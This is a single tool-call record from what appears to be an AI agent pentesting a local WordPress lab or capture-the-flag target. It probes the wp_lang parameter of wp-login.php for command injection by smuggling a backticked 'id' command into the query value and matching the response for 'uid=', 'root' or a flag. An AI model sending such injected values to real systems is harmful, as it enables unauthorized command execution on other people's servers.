# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 测试wp_lang参数命令注入回显与时间延迟","directly_call_identifier":"cmdi_test_wp_lang_param","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: wordpress_test_cookie=WP+Cookie+check","keyword":"uid=","method":"GET","query-params":"wp_lang=en_US`id`","redirect-times":0,"regexp-match":"uid=|root|www-data|flag\\{","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32798/wp-login.php"},"next_movements":[{"id":"cmdi_test_other_params","op":"doing"}]}
```

